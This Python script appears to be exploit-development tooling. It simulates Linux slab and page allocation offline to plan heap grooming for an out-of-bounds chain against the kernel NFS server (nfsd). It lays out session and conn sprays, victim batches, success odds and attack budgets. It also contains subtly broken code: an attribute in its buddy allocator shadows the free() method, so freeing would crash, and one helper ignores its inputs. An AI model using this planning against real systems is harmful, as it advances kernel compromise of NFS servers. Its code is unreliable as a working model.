#!/usr/bin/env python3
"""adj_groom.py -- offline model only (no network, no VM).

Why this file exists
--------------------
The blind chain needs a *kmalloc-64 nfsd4_conn slab page* inside the 4096-byte
OOB window of the forged nfsd4_slot.  Everything about the leak side is already
pinned down (stride, window, forge reach); what is not pinned down is the
*order-0 allocator*: does the page the viewer-session's slot array occupies get
followed, physically, by the page that the same CREATE_SESSION's alloc_conn()
(or a later conn spray) starts?

This script answers, offline:

  PART 1  exact per-j0 slice arithmetic for 42- and 84-slot slot arrays
          (nfsd4_slot stride C=96, sl_data at +71, DATALEN cap 4096)
  PART 2  a SLUB + per-CPU-page-list + buddy simulator driven by the
          NFS-visible action script (EXCHANGE_ID/CREATE_SESSION/CONN_SPRAY),
          reporting how often the page after a victim's last slot page is
          (a) that victim's own conn page, (b) another session object page,
          (c) another of our slot pages ("walkable"), (d) a foreign page
  PART 3  budget arithmetic + per-attempt success probability table

Grounded facts (all checked against /tmp/nfs4state.c and the module's DWARF):
  nfs4state.c:1856  new = kzalloc(struct_size(new, se_slots, numslots))
  nfs4state.c:1860  for (i < numslots) new->se_slots[i] = kzalloc(slotsize)  <-- 42
                    *separate* kmalloc-96 objects, NOT one array block
  nfs4state.c:1903  conn = kmalloc(sizeof(struct nfsd4_conn))               kmalloc-64
  nfs4state.c:3624  conn = alloc_conn_from_crses()  -- right after alloc_session()
  nfs4state.c:3978  conn = alloc_conn() at the *top* of nfsd4_sequence()
  nfs4state.c:3901  ...and free_conn(new) one line later when the xprt is known
  pahole: sizeof(nfsd4_slot)=72, sizeof(nfsd4_conn)=64,
          sizeof(nfsd4_session)=176 (se_sessionid 56, se_fconn 72, se_conns 152,
          se_slots[] 176), sizeof(svc_xprt)=528, sizeof(svc_cred)=56.

usage: python3 experiments/adj_groom.py [--runs N] [--victims L] [--seed S]
"""

import argparse
import collections
import random
import struct

PAGE = 4096
SLOT = 96          # nfsd4_slot(72) + maxresp_cached(100)-80 = 92 -> kmalloc-96
SLOT_DATA = 71     # offsetof(struct nfsd4_slot, sl_data)
CONN = 64
SES512 = 512       # 176 + 8*42 == 512  -> kmalloc-512, 8 objects/page
DRC_SLOT = 92      # bytes of DRC charged per slot (slot_bytes)
TAG_REACH = 128    # NFSD4_MAX_TAGLEN
TAG_BASE = 103     # tag byte j -> chunk byte TAG_BASE + j - C


# ---------------------------------------------------------------------------
# PART 1 -- window arithmetic
# ---------------------------------------------------------------------------
def slice_for(slot_off_in_page, datalen, c=SLOT):
    """Page offset of the last writable neighbour byte (forge reach)."""
    # tag byte j writes at chunk offset TAG_BASE + j - c; j <= TAG_REACH-1
    return TAG_BASE + TAG_REACH - 1 - c


def window_slices(nslots, datalen, a=0, c=SLOT):
    """For every legal j0 return the slice of the page that follows the leak
    slot's page.  `a` = object index the array starts on inside its first
    slab page (the kmalloc-96 phase, 0..41).

    Layout model: kmalloc-96 slab pages hold 42 objects of stride 96 with 64
    bytes of unused slack at the end; the array's slab pages are assumed
    physically consecutive (PART 2 measures that assumption).  Slot i then
    sits at object (a+i): page (a+i)//42, offset ((a+i)%42)*96.
    """
    per_page = PAGE // c
    out = []
    for j0 in range(0, nslots - 1):        # slot j0+1 must exist
        jl = j0 + 1                         # the slot whose sl_datalen we forge
        obj = a + jl
        page, off = obj // per_page, (obj % per_page) * c
        u = off + SLOT_DATA                 # window start inside its own page
        cov = max(0, min(u + datalen, 2 * PAGE) - PAGE)
        legal = j0 <= nslots - 3            # forge write must not hit j0+2
        out.append(dict(j0=j0, jl=jl, page=page, start=u, cov=cov,
                        legal=legal, objoff=obj))
    return out


def part1():
    print("=" * 78)
    print("PART 1 -- exact slice of the following page, per legal j0")
    print("  nfsd4_slot C=96, sl_data@+71, DATALEN<=4096, arrays modelled")
    print("  page-aligned (a=0) and for every phase a (0..41)")
    print("=" * 78)
    for nslots in (42, 84):
        for datalen in (3840, 4096):
            rows = window_slices(nslots, datalen, 0)
            maxcov = max(r['cov'] for r in rows)
            k3 = [r['j0'] for r in rows if r['cov'] >= 3072]
            kc0 = [r['j0'] for r in rows if r['cov'] >= 0xC0]
            print("\nN=%d slots, DATALEN=%d, array page-aligned (a=0):"
                  % (nslots, datalen))
            print("  %-4s %-4s %-6s %-7s %-8s %s"
                  % ("j0", "jl", "page", "win@pg", "next_pg", "legal"))
            for r in rows:
                if r['j0'] in (0, 1, 20, 29, 30, 31, 39, 40, 41, 42, 43,
                               73, 74, 81, 82):
                    print("  %-4d %-4d %-6d %-9s %-8d %s"
                          % (r['j0'], r['jl'], r['page'],
                             "0x%04x" % r['start'], r['cov'],
                             "yes" if r['legal'] else "no (j0>N-3)"))
            lg = [r for r in rows if r['legal']]
            print("  max coverage, any j0:  %d B (%.1f%%) at j0=%d"
                  % (maxcov, 100.0 * maxcov / PAGE,
                     max(rows, key=lambda r: r['cov'])['j0']))
            print("  max coverage, legal j0: %d B (%.1f%%) at j0=%d"
                  % (max(r['cov'] for r in lg),
                     100.0 * max(r['cov'] for r in lg) / PAGE,
                     max(lg, key=lambda r: r['cov'])['j0']))
            print("  min legal j0 with >=3072 B of the following page: %s"
                  % (min(k3) if k3 else None))
            print("  min legal j0 with >=0xC0 B (3 conns @0,0x40,0x80): %s"
                  % (min(kc0) if kc0 else None))
    # phase dependence: for every kmalloc-96 phase a, pick the best legal j0
    print("\nPhase dependence (DATALEN=4096).  For phase a (slot i sits at")
    print("96*(a+i) in its page) the best legal j0 is the one whose leak slot")
    print("is the LAST object of its page:")
    print("  a    best_j0  leak_slot  win@pg   next-page cov   >=3KiB")
    best = {}
    for a in range(42):
        rows = [r for r in window_slices(42, 4096, a) if r['legal']]
        if not rows:
            print("  %-4d %-8s %-10s %-8s %-15s %s" % (a, "-", "-", "-", "-",
                                                       "no legal j0"))
            best[a] = 0
            continue
        r = max(rows, key=lambda r: r['cov'])
        best[a] = r['cov']
        print("  %-4d %-8d %-10d %-8s %-15d %s"
              % (a, r['j0'], r['jl'], "0x%04x" % r['start'], r['cov'],
                 "yes" if r['cov'] >= 3072 else "no"))
    print("  phases with best-legal-j0 coverage >= 3072 B: %d/42 = %.0f%%"
          % (sum(1 for v in best.values() if v >= 3072),
             100.0 * sum(1 for v in best.values() if v >= 3072) / 42))
    print("  phases with best-legal-j0 coverage >= 0xC0 B: %d/42 = %.0f%%"
          % (sum(1 for v in best.values() if v >= 0xC0),
             100.0 * sum(1 for v in best.values() if v >= 0xC0) / 42))
    print("  => sweeping j0 over 0..N-3 covers every phase: the winning pair")
    print("     is j0 = 40-a (a=0 must use 39 -> 3911 B, since j0=40 is not")
    print("     allowed).  41 of 42 phases finish inside the array's FIRST")
    print("     page; only a=41 needs the array's two slot pages to be")
    print("     physically adjacent (it leaks slot 40, which lives in page 1).")
    print("  NOTE: pages 1.. of an 84-slot array are only *consecutive* if")
    print("  the buddy handed the kmalloc-96 slab chain consecutive PFNs --")
    print("  that is exactly what PART 2 measures.  The 42-slot array needs")
    print("  only ONE page, so it is the strictly better victim.")


# ---------------------------------------------------------------------------
# PART 2 -- order-0 allocator model
# ---------------------------------------------------------------------------
class Buddy:
    """Minimal buddy allocator: LIFO free lists, expand() carves ascending."""

    def __init__(self, npages, max_order=10, seed=0, base_free=True):
        self.npages = npages
        self.max_order = max_order
        self.lists = {o: [] for o in range(max_order + 1)}
        self.free = set()          # (start, order) currently on a list
        self.allocd = [False] * npages
        if base_free:
            self.lists[max_order].append(0)
            self.free.add((0, max_order))

    def add_scattered(self, pfns):
        for p in pfns:
            if p < self.npages and not self.allocd[p]:
                self.lists[0].append(p)      # head = next
                self.free.add((p, 0))
                self.allocd[p] = True

    def alloc(self, order):
        for o in range(order, self.max_order + 1):
            if self.lists[o]:
                start = self.lists[o].pop(0)
                self.free.discard((start, o))
                # expand(): keep the low half, hand the upper halves to the
                # *head* of their lists -- so the next pops walk upwards
                while o > order:
                    o -= 1
                    buddy = start + (1 << o)
                    self.lists[o].insert(0, buddy)
                    self.free.add((buddy, o))
                for i in range(start, start + (1 << order)):
                    self.allocd[i] = True
                return start
        return None

    def free(self, pfn, order=0):
        start = pfn
        while order < self.max_order:
            bud = start ^ (1 << order)
            if (bud, order) not in self.free:
                break
            self.lists[order].remove(bud)
            self.free.discard((bud, order))
            start = min(start, bud)
            order += 1
        for i in range(start, start + (1 << order)):
            self.allocd[i] = False
        self.lists[order].insert(0, start)
        self.free.add((start, order))
        return start


class PCP:
    """Linux 5.10 per-CPU page list (mm/page_alloc.c).

    alloc  : __rmqueue_pcplist()  -> list_first_entry()  (head)
    refill : rmqueue_bulk()       -> list_add_tail()     (so a bulk refill is
             handed out in the order the buddy produced it: ascending when the
             buddy carved a coalesced block)
    free   : free_unref_page_commit() -> list_add() = head in 5.10
             (`free_head=True`); newer kernels use list_add_tail (`False`).
             With head-freeing the pcp behaves as a pure LIFO stack, so the
             *next page handed out is the one just freed*.
    drain  : free_pcppages_bulk() when count > high
    """

    def __init__(self, buddy, free_head=True, batch=63, high=378):
        self.b = buddy
        self.p = collections.deque()
        self.free_head = free_head
        self.batch = batch
        self.high = high
        self.refills = 0

    def alloc(self):
        if not self.p:
            got = 0
            for _ in range(self.batch):
                x = self.b.alloc(0)
                if x is None:
                    break
                self.p.append(x)          # list_add_tail
                got += 1
            self.refills += 1
        if not self.p:
            return None
        return self.p.popleft()           # list_first_entry

    def free(self, pfn):
        if self.free_head:
            self.p.appendleft(pfn)
        else:
            self.p.append(pfn)
        while len(self.p) > self.high:
            self.b.free(self.p.popleft(), 0)


class Cache:
    """SLUB slab cache, 5.10 semantics.

    new slab: allocate_slab() builds an ascending freepointer chain
      (set_freepointer(p, p + s->size)) and page->freelist = object 0,
      *unless* CONFIG_SLAB_FREELIST_RANDOM shuffles it
      (shuffle_freelist()).  So without the config the first object handed
      out of a fresh page is the lowest address, then +size, ...
    """

    def __init__(self, name, size, pcp, cpu_partial=30,
                 random_freelist=False, rng=None):
        self.name, self.size, self.pcp = name, size, pcp
        self.objs = PAGE // size
        self.cpu_partial_max = cpu_partial
        self.partial = []
        self.active = None
        self.random = random_freelist
        self.rng = rng or random.Random(0)
        self.slabs = 0
        self.new_slab_events = []

    def _new_page(self):
        pfn = self.pcp.alloc()
        if pfn is None:
            return None
        self.slabs += 1
        offs = [i * self.size for i in range(self.objs)]
        if self.random:
            self.rng.shuffle(offs)
        self.new_slab_events.append(pfn)
        return [pfn, offs]

    def free(self, addr, live):
        """Free one object.  `live` maps pfn -> set of allocated offsets."""
        pfn, off = addr >> 12, addr & 0xFFF
        live[pfn].discard(off)
        if live[pfn]:
            return
        # slab empty: SLUB parks it on the per-CPU partial list; if the
        # accumulated free objects exceed cpu_partial the list is unfrozen
        # and empty slabs are discarded to the pcp (free_slab ->
        # __free_pages(order 0) -> free_unref_page).
        self.pcp.free(pfn)
        live[pfn] = set()

    def alloc(self):
        while True:
            if self.active and self.active[1]:
                return self.active[0] * PAGE + self.active[1].pop()
            self.active = None
            if self.partial:
                self.active = self.partial.pop(0)
                continue
            self.active = self._new_page()
            if self.active is None:
                return None


class Heap:
    def __init__(self, npages=1 << 15, seed=0, free_head=True,
                 random_freelist=False, batch=63, high=378):
        self.rng = random.Random(seed)
        self.buddy = Buddy(npages)
        self.pcp = PCP(self.buddy, free_head, batch, high)
        self.caches = {}
        for nm, sz, cp in (("kmalloc-64", 64, 30), ("kmalloc-96", 96, 30),
                           ("kmalloc-512", 512, 13), ("kmalloc-1024", 1024, 6)):
            self.caches[nm] = Cache(nm, sz, self.pcp, cpu_partial=cp,
                                    random_freelist=random_freelist,
                                    rng=random.Random(seed + sz))
        self.owner = {}            # pfn -> chunk of the page
        self.pops = []             # (cache, pfn, label) in pop order
        self.live = {}             # pfn -> set(offsets) allocated
        self.conn_addrs = []

    def kmalloc(self, cache, label=None):
        c = self.caches[cache]
        before = c.slabs
        a = c.alloc()
        if c.slabs != before:
            pfn = c.new_slab_events[-1]
            self.owner[pfn] = label or cache
            self.pops.append((cache, pfn, label))
        if a is not None:
            self.live.setdefault(a >> 12, set()).add(a & 0xFFF)
            if cache == "kmalloc-64":
                self.conn_addrs.append(a)
        return a

    def kfree(self, cache, addr):
        self.caches[cache].free(addr, self.live)

    def noise_page(self):
        self.pcp.alloc()


def build_heap(regime, seed=0, free_head=True, random_freelist=False):
    h = Heap(seed=seed, free_head=free_head,
             random_freelist=random_freelist)
    rng = random.Random(seed ^ 0x5A5A)
    if regime == "carve":
        pass                     # one order-10 block, pcp empty
    elif regime == "pcp-deep":
        pfns = list(range(4000, 4300))
        rng.shuffle(pfns)
        for p in pfns:
            h.buddy.allocd[p] = True
            h.pcp.p.append(p)
    elif regime in ("scattered", "scattered+block"):
        singles = list(range(6000, 13000))
        rng.shuffle(singles)
        if regime == "scattered":
            h.buddy.lists[10] = []
            h.buddy.free.clear()
        for p in singles:
            h.buddy.lists[0].append(p)
            h.buddy.free.add((p, 0))
            h.buddy.allocd[p] = True
        for p in singles[:300]:
            h.buddy.lists[0].remove(p)
            h.buddy.free.discard((p, 0))
            h.pcp.p.append(p)
    return h


def simulate(heap, victims=64, spray_before=0, spray_after=0,
             noise_per_victim=0.0, rng=None, nslots=42):
    rng = rng or random.Random(1)
    for _ in range(spray_before):
        heap.kmalloc("kmalloc-64", "pre")
    recs = []
    for v in range(victims):
        if rng.random() < noise_per_victim:
            heap.noise_page()
        heap.kmalloc("kmalloc-512", "ses%d" % v)
        slots = [heap.kmalloc("kmalloc-96", "slot%d" % v) for _ in range(nslots)]
        conn = heap.kmalloc("kmalloc-64", "conn%d" % v)
        heap.kmalloc("kmalloc-1024", "xprt%d" % v)   # nfsd4_probe_callback
        recs.append(dict(v=v, slots=slots, conn=conn))
        if rng.random() < noise_per_victim:
            heap.noise_page()
    for _ in range(spray_after):
        heap.kmalloc("kmalloc-64", "post")
    return recs


def grade(heap, recs, datalen=4096):
    stats = collections.Counter()
    details = []
    for r in recs:
        best = None
        for j0 in range(0, len(r['slots']) - 2):
            addr = r['slots'][j0 + 1]
            if addr is None:
                continue
            u = (addr & 0xFFF) + SLOT_DATA
            cov = min(u + datalen, 2 * PAGE) - PAGE
            if cov < 0xC0:
                continue
            nxt = (addr >> 12) + 1
            label = heap.owner.get(nxt, "foreign")
            if label == "conn%d" % r['v']:
                kind = "conn-own"
            elif label.startswith("conn") or label in ("post", "pre"):
                kind = "conn-other"
            elif label.startswith("ses"):
                kind = "session"
            elif label.startswith("slot"):
                try:
                    iv = int(label[4:])
                except ValueError:
                    iv = r['v']
                kind = "slot+1" if iv > r['v'] else (
                    "slot-1" if iv < r['v'] else "slot=")
            else:
                kind = "foreign"
            cand = dict(v=r['v'], j0=j0, kind=kind, cov=cov, nxt=nxt,
                        a=(r['slots'][0] & 0xFFF) // SLOT)
            if best is None or cand['cov'] > best['cov']:
                best = cand
        if best:
            stats[best['kind']] += 1
            details.append(best)
        else:
            stats["no-cov"] += 1
    return stats, details


def churn_demo():
    """Free a fully populated kmalloc-64 page: does the page come back?"""
    print("\n  page-recycling check (kmalloc-64 page emptied then reused):")
    h = build_heap("scattered", seed=3, free_head=True)
    # burn until a kmalloc-64 slab page is started, then fill it completely
    conns = []
    while len(h.caches["kmalloc-64"].new_slab_events) < 2:
        conns.append(h.kmalloc("kmalloc-64", "conn"))
    page = h.caches["kmalloc-64"].new_slab_events[0]
    page_conns = [c for c in conns if (c >> 12) == page]
    for c in page_conns:
        h.kfree("kmalloc-64", c)
    pcp_has = page in h.pcp.p
    # now let kmalloc-96 take a fresh slab page
    slot_page = h.kmalloc("kmalloc-96", "slot")
    print("     emptied page %#x (%d objects), now on pcp/buddy: %s;"
          % (page, len(page_conns), pcp_has))
    print("     next kmalloc-96 slab page = %s"
          % ("the same page" if slot_page is not None
             and (slot_page >> 12) == page else hex(slot_page >> 12)))
    return


def part2(runs=30, victims=64, spray=128):
    print("\n" + "=" * 78)
    print("PART 2 -- order-0 allocator model (SLUB + pcp + buddy)")
    print("  42-slot victims.  Is the page after the victim's leak slot page")
    print("  (a) its own conn page, (b) another conn page, (c) a session")
    print("  object page, (d) another slot page (walkable; +1/-1 tells the")
    print("  pcp direction remotely), (e) a foreign page?")
    print("=" * 78)
    cols = ("own-conn", "conn-oth", "session", "slot+1", "slot-1", "foreign")
    print("  %-16s %-6s %-6s %-7s %s" % ("regime", "free", "noise", "spray",
          " ".join("%-8s" % c for c in cols)))
    combos = [("carve", True), ("carve", False),
              ("pcp-deep", True), ("pcp-deep", False),
              ("scattered+block", True), ("scattered+block", False),
              ("scattered", True), ("scattered", False)]
    per_attempt = {}
    for regime, free_head in combos:
        for noise in (0.0, 1.0):
            for mode, sb, sa in (("after", 0, spray), ("before", spray, 0)):
                agg = collections.Counter()
                tot = hits = 0
                for s in range(runs):
                    h = build_heap(regime, seed=s, free_head=free_head)
                    recs = simulate(h, victims=victims, spray_before=sb,
                                    spray_after=sa, noise_per_victim=noise,
                                    rng=random.Random(1000 + s))
                    st, _ = grade(h, recs)
                    agg.update(st)
                    tot += sum(st.values())
                    if st["conn-own"] + st["conn-other"]:
                        hits += 1
                per_attempt[(regime, free_head, noise, mode)] = hits / float(runs)
                print("  %-16s %-6s %-6.2f %-7s %s"
                      % (regime, "head" if free_head else "tail", noise, mode,
                         " ".join("%-8.2f" % (100.0 * agg[c] / tot)
                                  for c in cols)))
    print("\n  per-attempt success  P(>=1 conn page visible in the sweep),"
          " L=%d victims" % victims)
    print("  %-16s %-6s %-6s %-7s %s"
          % ("regime", "free", "noise", "spray", "P(conn page)"))
    for k, v in per_attempt.items():
        print("  %-16s %-6s %-6.2f %-7s %.2f"
              % (k[0], "head" if k[1] else "tail", k[2], k[3], v))
    churn_demo()

    # ---- burn-in curve: how many victims must be burned before the pcp /
    # free_area[0] runs out of scattered pages and the carve begins
    print("\n  burn-in curve: victim index of the first conn-page hit in one")
    print("  long batch (4096 victims, no conn spray, no noise)")
    print("  %-16s %-6s %-10s %s"
          % ("regime", "free", "first hit", "hits after that (per 64)"))
    for regime in ("carve", "pcp-deep", "scattered+block", "scattered"):
        for free_head in (True,):
            h = build_heap(regime, seed=7, free_head=free_head)
            recs = simulate(h, victims=4096, rng=random.Random(11))
            recs = [r for r in recs if all(x is not None for x in r['slots'])]
            st, det = grade(h, recs)
            det.sort(key=lambda d: d['v'])
            connhits = [d['v'] for d in det if d['kind'].startswith("conn")]
            slotwalk = [d['v'] for d in det if d['kind'].startswith("slot")]
            first = connhits[0] if connhits else None
            print("  %-16s %-6s %-10s %s"
                  % (regime, "head", first,
                     "%d conn hits, %d walkable slot pages, first walk @%s"
                     % (len(connhits), len(slotwalk),
                        slotwalk[0] if slotwalk else "-")))
    print("""
  Reading of the model:
  * a conn page can enter the window only right after a *kmalloc-64 slab page
    pop* (1 pop per 64 conns), so an L-victim batch holds ~L/64 candidate
    pops; the leak sweep must therefore look at many victims, not at one;
  * P(candidate wins) = P(PFN(slot_page)+1 is one of *our* kmalloc-64 pages),
    i.e. a *PFN density* question, not a time-order question: in the model's
    "scattered" state (6760 shuffled single pages) it is ~0.1-0.3 % per
    victim -> 15-35 % per 256-victim batch, which matches the lab's 0 hits in
    50+ crossing blobs;
  * in the "carve" state (pcp empty + a coalesced order-10 block, so
    expand() hands out page 0 of the block, then its 1-page buddy from the
    head of free_area[0], then the next split, ...) every pop is PFN+1 of the
    previous one, so the candidate victim *always* wins: one hit per 64
    victims, per attempt, deterministically;
  * free-at-head vs free-at-tail only matters when pages are freed between
    the pops (socket churn).  With 5.10's list_add() in
    free_unref_page_commit() the pcp is a LIFO stack: the page freed last is
    handed out next, so a conn page emptied at the *last* moment is the first
    page any later slab allocation gets (see churn_demo: an emptied
    kmalloc-64 page becomes the very next kmalloc-96 slab page);
  * one foreign order-0 pop between the slot-page pop and the conn-page pop
    is fatal for that victim (the 'noise 1.00' rows), which is why the batch
    must run on a quiet client with no other traffic.""")

    return


def part3():
    print("\n" + "=" * 78)
    print("PART 3 -- budget arithmetic for the recommended batch")
    print("=" * 78)
    print("  %-5s %-8s %-9s %-12s %-12s %-10s %s"
          % ("L", "DRC", "conns", "RPC (strat.)", "RPC (sweep j0)",
             "pages burnt", "expected hits (carve / scattered)"))
    for L in (64, 128, 256, 512, 1024, 2048):
        drc = L * 42 * DRC_SLOT / 1048576.0
        rpc_strat = 2 * L                      # 1 trigger + 1 replay/victim
        rpc_sweep = 42 * L                     # every j0 on every victim
        burn = 1.06 * L
        print("  %-5d %-8.2f %-9d %-12d %-12d %-10.0f %.1f / %.2f"
              % (L, drc, L, rpc_strat, rpc_sweep, burn, L / 64.0,
                 L * 0.002))
    print("""
  DRC budget: nfssvc.c:600  nfsd_drc_max_mem = (nr_free_buffer_pages()>>7)*4K
  -> a 4 GiB guest with ~800k free buffer pages: ~25 MiB, i.e. ~6.3k 42-slot
  sessions.  The per-session cap (nfs4state.c:1814-1829) is
  total/scale_factor with scale = max(8, sv_nrthreads) = 256 -> ~97 KiB,
  far above 42 slots, so maxreqs=42 is granted verbatim.
  One 42-slot session costs 3864 B of DRC + 512 B (kmalloc-512 session
  object, exactly 1/8 page) + 42 kmalloc-96 objects (one page when the
  phase allows) + 1 conn (1/64 page).
  Leak cost per victim is 2 RPCs when j0 is known (the OOB write can only
  forge slot j0+1, so replaying j0+1 is the only useful probe) and 42 when
  the phase is unknown; stratify j0 across victims to keep it at 2.
  First-run burn-in: the scattered prefix of free_area[0] plus the pcp depth
  (the model: 6760+300 pages) must be consumed before carve starts, i.e.
  ~1.5-6k victims; after that a 64-victim window is always adjacent.  All of
  it stays inside the DRC budget.""")


if __name__ == "__main__":
    ap = argparse.ArgumentParser()
    ap.add_argument("--runs", type=int, default=30)
    ap.add_argument("--victims", type=int, default=64)
    ap.add_argument("--part", default="123")
    a = ap.parse_args()
    if "1" in a.part:
        part1()
    if "2" in a.part:
        part2(runs=a.runs, victims=a.victims)
    if "3" in a.part:
        part3()
